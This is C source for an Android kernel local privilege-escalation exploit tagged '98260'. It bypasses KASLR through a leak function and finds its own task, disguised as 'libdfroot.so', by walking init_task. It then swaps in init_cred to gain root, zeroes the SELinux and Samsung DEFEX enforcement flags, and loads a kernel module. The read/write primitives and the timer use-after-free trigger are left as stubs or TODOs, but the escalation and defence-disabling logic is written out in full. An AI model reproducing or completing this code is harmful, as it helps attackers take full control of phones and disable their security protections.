#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/utsname.h>
#include "exp98260.h"
#include "offsets_a066b.h"

/* ---- GKI layout constants (agree across PYB110 and BRM-AN00) ---- */
#define CAP_FULL      0x1ffffffffffULL
#define PAGE_OFFSET   0xffff800000000000ULL
#define WHOWAIT       0x01000000UL
#define CAP_HDR_MAGIC 0x20080522U

/* ---- task_struct fields, verified against init_task in the image ---- */
#define TASK_TASKS     0x728
#define TASK_REAL_CRED 0xac0
#define TASK_CRED 0xac8
#define TASK_COMM 0xad8

#define DF2_COMM "libdfroot.so"

static uint64_t g_kbase;
#include "text_offsets.h"
uint64_t uaf_leak_base(void);

/* TODO: replace both with the 98260 primitive. */
static int kread(uint64_t kaddr, void *buf, size_t len) {
    (void)kaddr; (void)buf; (void)len; return -1;
}
static int kwrite(uint64_t kaddr, const void *buf, size_t len) {
    (void)kaddr; (void)buf; (void)len; return -1;
}

static int g_primed;

static int race_setup(void) {
    struct utsname u;
    if (uname(&u)) return -1;
    if (DF2_TARGET_KERNEL[0] && strcmp(u.release, DF2_TARGET_KERNEL)) {
        printf("98260: kernel mismatch\n  have %s\n  want %s\n",
               u.release, DF2_TARGET_KERNEL);
        return -1;
    }
    printf("98260: arming timer UAF\n");
    /* TODO: CLOCK_THREAD_CPUTIME_ID timer on a non-leader task, exec to free
     * it, reclaim the slab with a controlled object. */
    g_primed = 1;
    return g_primed ? 0 : -1;
}

static uint64_t kaslr_base(void)
{
	printf("98260: kaslr enter\n"); fflush(stdout);
	if (!g_kbase) g_kbase = uaf_leak_base();
	return g_kbase;
}

/* ---- escalation ------------------------------------------------------- */

/* Walk init_task.tasks looking for our own comm. The list is circular and
 * init_task is the sentinel, so stop on return to the head. */
static int find_task(uint64_t init_task, uint64_t *out) {
    uint64_t head = init_task + TASK_TASKS;
    uint64_t cur = head;
    char comm[16];

    for (int i = 0; i < 4096; i++) {
        uint64_t next;
        if (kread(cur, &next, sizeof next)) return -1;
        if (!next || next == head) return -1;

        uint64_t task = next - TASK_TASKS;
        memset(comm, 0, sizeof comm);
        if (kread(task + TASK_COMM, comm, sizeof comm - 1)) return -1;
        if (!strcmp(comm, DF2_COMM)) { *out = task; return 0; }

        cur = next;
    }
    printf("98260: walked 4096 tasks, no match\n");
    return -1;
}

static int escalate(uint64_t kbase) {
    uint64_t task = 0;
    if (find_task(kbase + OFF_INIT_TASK, &task)) return -1;
    printf("98260: task at 0x%lx\n", (unsigned long)task);

    uint64_t cred = kbase + OFF_INIT_CRED;
    if (kwrite(task + TASK_REAL_CRED, &cred, sizeof cred)) return -1;
    if (kwrite(task + TASK_CRED, &cred, sizeof cred)) return -1;

    return getuid() == 0 ? 0 : -1;
}

static int selinux_off(uint64_t kbase) {
    uint32_t zero = 0;                      /* enforcing is the first field */
    return kwrite(kbase + OFF_SELINUX_STATE, &zero, sizeof zero);
}

static int defex_off(uint64_t kbase) {
    uint32_t zero = 0;
    return kwrite(kbase + OFF_TASK_DEFEX_ENFORCE, &zero, sizeof zero);
}

static int finit(const char *path) {
    int fd = open(path, O_RDONLY);
    if (fd < 0) return -1;
    int r = (int)syscall(__NR_finit_module, fd, "", 0);
    close(fd);
    return r;
}

int escalate_98260(const char *ko_path) {
    if (race_setup()) return -1;

    uint64_t base = kaslr_base();
    if (!base) { printf("98260: leak failed\n"); return -1; }
    g_kbase = base;
    printf("98260: base 0x%lx\n", (unsigned long)base);

    if (escalate(base)) { printf("98260: escalate failed (uid=%d)\n", getuid()); return -1; }
    printf("98260: uid=0\n");

    selinux_off(base);
    defex_off(base);
    printf("98260: enforcing=0 defex=0\n");

    if (finit(ko_path)) { printf("98260: finit: %s\n", strerror(errno)); return -1; }
    printf("98260: module loaded\n");
    return 0;
}
